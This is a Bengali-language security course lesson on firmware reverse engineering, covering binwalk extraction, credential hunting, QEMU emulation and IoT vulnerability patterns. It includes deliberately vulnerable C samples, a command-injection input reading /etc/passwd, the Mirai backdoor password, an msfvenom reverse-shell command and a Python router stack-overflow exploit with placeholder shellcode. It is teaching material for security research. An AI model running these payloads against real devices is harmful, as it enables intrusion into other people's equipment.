# ক্লাস ০৭: Firmware Reverse Engineering — Binwalk, QEMU, 0-day 🔧

> **লেভেল:** Elite | **পূর্বশর্ত:** Linux, C, Assembly basics, Binary analysis

---

## 🎯 এই ক্লাসে যা শিখব

- Firmware structure analysis (RTOS, Linux-based)
- Filesystem extraction ও analysis
- QEMU দিয়ে firmware emulation
- Static ও dynamic vulnerability analysis
- Real-world IoT CVE research
- Exploit development for embedded targets

---

## 🔬 Firmware Analysis Workflow

```
Firmware.bin
    ↓
binwalk analysis
    ↓
Filesystem extraction (squashfs/cramfs/jffs2)
    ↓
File inventory (passwd, config, binaries)
    ↓
Binary analysis (strings, radare2, ghidra)
    ↓
Emulation (QEMU/firmae)
    ↓
Dynamic testing (gdb, strace, fuzz)
    ↓
Exploit development
```

---

## 📦 Firmware Extraction

```bash
# binwalk - Swiss army knife for firmware
sudo apt install binwalk

# Basic analysis
binwalk firmware.bin

# Signature scan output example:
# DECIMAL     HEX     DESCRIPTION
# 0           0x0     TRX firmware header, ...
# 28          0x1C    LZMA compressed data...
# 1048576     0x100000 Squashfs filesystem, ...

# Extract everything
binwalk -e --run-as=root firmware.bin
# বা
binwalk -Me firmware.bin  # Matryoshka (recursive)

# Manual extraction (যদি binwalk fail করে)
dd if=firmware.bin bs=1 skip=1048576 of=fs.squashfs
unsquashfs fs.squashfs

# JFFS2 filesystem
modprobe mtdblock
modprobe jffs2
dd if=firmware.bin of=/dev/mtdblock0
mount -t jffs2 /dev/mtdblock0 /mnt/jffs2
```

---

## 🔍 Filesystem Analysis

```bash
# Extract করার পরে:
cd _firmware.bin.extracted/squashfs-root/

# 1. Users ও passwords
cat etc/passwd
cat etc/shadow
# Default credentials check করুন!

# 2. Configuration files
find . -name "*.conf" -o -name "*.cfg" -o -name "*.xml" | head -50
grep -r "password\|passwd\|secret\|key" etc/ --include="*.conf"

# 3. Hardcoded credentials
grep -r "admin\|root\|guest" etc/ 2>/dev/null
grep -r "http://" . --include="*.sh" --include="*.conf"

# 4. Crypto keys
find . -name "*.pem" -o -name "*.key" -o -name "*.crt"
find . -name "id_rsa" -o -name "authorized_keys"

# 5. Web interface
find . -path "*/www/*" -o -path "*/webroot/*" | head -30

# 6. SUID บinaries
find . -perm -4000 2>/dev/null

# 7. Binary list
find . -type f -executable | file -f - | grep ELF
```

---

## 🖥️ QEMU Emulation

```bash
# FirmAE - Automated firmware emulation
git clone --recursive https://github.com/pr0v3rbs/FirmAE
cd FirmAE
./install.sh

# Firmware emulate করুন
sudo ./run.sh -r INFER router_firmware.bin
# Web interface → http://192.168.0.1/

# Manual QEMU emulation (MIPS example)
sudo apt install qemu-user-static qemu-system-mips

# chroot দিয়ে execute করুন
sudo cp $(which qemu-mipsel-static) squashfs-root/usr/bin/
sudo chroot squashfs-root qemu-mipsel-static /bin/sh

# ARM (Raspberry Pi-like firmware)
sudo cp $(which qemu-arm-static) squashfs-root/usr/bin/
sudo chroot squashfs-root qemu-arm-static /usr/sbin/httpd

# Network setup for emulated service
sudo tunctl -t tap0
sudo ifconfig tap0 192.168.100.1 netmask 255.255.255.0 up
```

---

## 🐛 Vulnerability Analysis

### Static Code Analysis

```bash
# 1. Vulnerable functions খুঁজুন
cd squashfs-root/usr/sbin/
strings httpd | grep -i "strcpy\|sprintf\|gets\|system\|popen"

# 2. Ghidra analysis
# Functions: main(), handle_request(), parse_params()
# Look for: buffer sizes, user input handling

# 3. Radare2 দিয়ে analyze করুন
r2 -A httpd
# Commands:
# afl            - function list
# pdf @ main     - disassemble main
# axt sym.strcpy - XREFs to strcpy
# /R pop; jmp    - ROP gadgets

# 4. Binary Ninja / Cutter alternative
```

### Common Vulnerability Patterns

```c
// IoT vulnerabilities - সবচেয়ে common

// 1. Stack overflow in CGI parameter parsing
void handle_cgi(char *params) {
    char buf[256];
    strcpy(buf, params);  // ❌ No bounds check!
}
// HTTP: GET /cgi-bin/formLogin?username=AAAA...A(300)

// 2. Command injection
void ping_host(char *host) {
    char cmd[512];
    sprintf(cmd, "ping -c 1 %s", host);
    system(cmd);  // ❌ No sanitization!
}
// Input: ; cat /etc/passwd #

// 3. Format string
void log_error(char *msg) {
    printf(msg);  // ❌ msg should be format string
}
// Input: %x.%x.%x.%x → memory leak

// 4. Authentication bypass
// Hard-coded backdoor credentials
if (strcmp(password, "xc3511") == 0) // Mirai botnet!
    grant_access();
```

---

## 💥 Exploit for Embedded

```python
#!/usr/bin/env python3
# MIPS Router Stack Overflow Exploit

import socket
import struct

# MIPS little-endian shellcode (reverse shell)
# msfvenom -p linux/mipsle/shell_reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f py
shellcode = b"\x28\x69\x01\x01..."  # placeholder

# ROP gadget (RA overwrite যথেষ্ট in MIPS — no CFG)
# MIPS: no NX in some old routers!
# gadget: stack pivot or direct shellcode jump

target_ip = "192.168.0.1"
target_port = 80

# CGI buffer overflow
payload = b"A" * 260        # Fill buffer
payload += b"B" * 4         # Saved FP (frame pointer)
payload += struct.pack("<I", 0x77fa1234)  # Return Address → shellcode
payload += b"\x90" * 16     # NOP sled
payload += shellcode

http_request = (
    f"GET /cgi-bin/formSysCmd?sysCmd="
    + payload.decode('latin-1')
    + " HTTP/1.1\r\n"
    f"Host: {target_ip}\r\n"
    f"Connection: close\r\n\r\n"
).encode('latin-1')

sock = socket.socket()
sock.connect((target_ip, target_port))
sock.send(http_request)
print(sock.recv(1024))
```

---

## 🛠️ Firmware Analysis Tools

| Tool           | ব্যবহার              |
| -------------- | -------------------- |
| **binwalk**    | Firmware analysis    |
| **FirmAE**     | Automated emulation  |
| **QEMU**       | CPU emulation        |
| **Ghidra**     | Binary decompilation |
| **radare2**    | CLI disassembler     |
| **checksec**   | Binary protections   |
| **patchelf**   | ELF patching         |
| **firmwalker** | Filesystem scanner   |

---

## ✅ চেকলিস্ট

- [ ] binwalk দিয়ে firmware analyze করেছি
- [ ] Filesystem extract ও credentials খুঁজেছি
- [ ] QEMU/FirmAE দিয়ে emulate করেছি
- [ ] Web interface access করেছি emulated firmware-এ
- [ ] Vulnerable CGI binary খুঁজেছি
- [ ] Command injection test করেছি
- [ ] PoC exploit লিখেছি
